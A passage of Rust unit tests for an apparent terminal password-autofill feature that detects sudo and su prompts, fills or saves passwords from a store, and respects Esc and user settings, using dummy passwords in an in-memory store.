        settle(&mut watch, &view(&lines));
        assert_eq!(watch.enter(&view(&lines), 1.0), Some(b"o".to_vec()));
        assert_eq!(watch.update(&view(&lines), &session(), 1.5), Some(b"ld\r".to_vec()));
        lines.extend(["su: Authentication failure", "deploy@web1:~$ "]);
        watch.update(&view(&lines), &session(), 4.0);
        assert_eq!(watch.notice, Some(Notice::Refused(Who::new("root", "web1"))));
        assert_eq!(watch.answer(false).unwrap(), None, "Keep it");

        lines.push("deploy@web1:~$ su root");
        watch.enter(&view(&lines), 5.0);
        lines.push("Password: ");
        settle(&mut watch, &view(&lines));
        assert!(watch.label().is_some(), "the old one is still offered");
        watch.typed("new");
        assert_eq!(watch.label(), None, "typing hides it");
        assert_eq!(watch.enter(&view(&lines), 6.0), None, "typed by hand: nothing filled");
        lines.push("root@web1:~# ");
        watch.update(&view(&lines), &session(), 6.5);
        let who = Who::new("root", "web1");
        assert_eq!(watch.notice, Some(Notice::Save(who.clone(), Secret::new("new"))));
        assert_eq!(watch.answer(true).unwrap(), Some(Change::Saved(who)));
        assert_eq!(saved(&store, "miftah:root@web1").as_deref(), Some("new"));
    }

    #[test]
    fn the_settings_turn_offers_off() {
        let store = store_with("miftah:alice@web1", "pw");
        let mut watch = Watch::new(store, || {});
        watch.offer = false;
        let prompt = view(&["[sudo] password for alice: "]);
        watch.update(&prompt, &session(), 0.0);
        assert_eq!(watch.label(), None);
        assert_eq!(watch.enter(&prompt, 0.0), None);

        let mut watch = Watch::new(Arc::new(MemoryStore::new()), || {});
        watch.offer_saving = false;
        settle(&mut watch, &prompt);
        watch.typed("pw");
        watch.enter(&prompt, 0.0);
        watch.update(&view(&["[sudo] password for alice: ", "ok"]), &session(), 1.0);
        assert_eq!(watch.notice, None, "no offer to save");
    }

    #[test]
    fn esc_hides_the_label_and_enter_then_fills_nothing() {
        let store = store_with("miftah:alice@web1", "pw");
        let mut watch = Watch::new(store, || {});
        let prompt = view(&["[sudo] password for alice: "]);
        settle(&mut watch, &prompt);
        assert!(watch.escape());
        assert!(!watch.escape(), "a second Esc goes to the program");
        assert_eq!(watch.label(), None);
        assert_eq!(watch.enter(&prompt, 0.0), None);
    }

    #[test]
    fn no_label_in_a_full_screen_program_or_without_a_prompt() {
        let store = store_with("miftah:alice@web1", "pw");
        let mut watch = Watch::new(store, || {});
        let mut prompt = view(&["[sudo] password for alice: "]);
        prompt.usable = false;
        watch.update(&prompt, &session(), 0.0);
        assert!(watch.at.is_none());
        watch.update(&view(&["alice@web1:~$ "]), &session(), 0.0);
        assert!(watch.at.is_none());
    }

    #[test]
    fn a_reply_that_never_comes_stops_the_watch() {
        let store = store_with("miftah:alice@web1", "pw");
        let mut watch = Watch::new(store, || {});
        let prompt = view(&["[sudo] password for alice: "]);
        settle(&mut watch, &prompt);
        watch.enter(&prompt, 0.0);
        assert!(watch.update(&prompt, &session(), 1.0).is_some(), "the rest went");
        watch.update(&view(&["[sudo] password for alice: ", ""]), &session(), JUDGE_SECONDS + 2.0);
        assert!(watch.judging.is_none() && watch.notice.is_none());
    }
}
